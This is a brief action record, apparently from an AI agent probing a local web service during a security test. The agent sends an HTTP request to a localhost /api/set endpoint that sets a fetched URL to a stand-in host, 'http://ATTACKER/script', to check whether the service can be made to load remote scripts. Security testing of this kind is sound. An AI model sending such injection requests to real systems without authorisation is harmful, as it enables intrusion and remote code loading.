# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"验证 api/set 触发 flask_api 抓取的 URL 是否使用 name 作为主机：设置 URL 为占位主机并读回，观察 name=127.0.0.1:32887 是否被注入","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"max-body-size":4096,"query":{"url":"http://ATTACKER/script"},"url":"http://127.0.0.1:32887/api/set"},"identifier":"set_url_placeholder"}
```

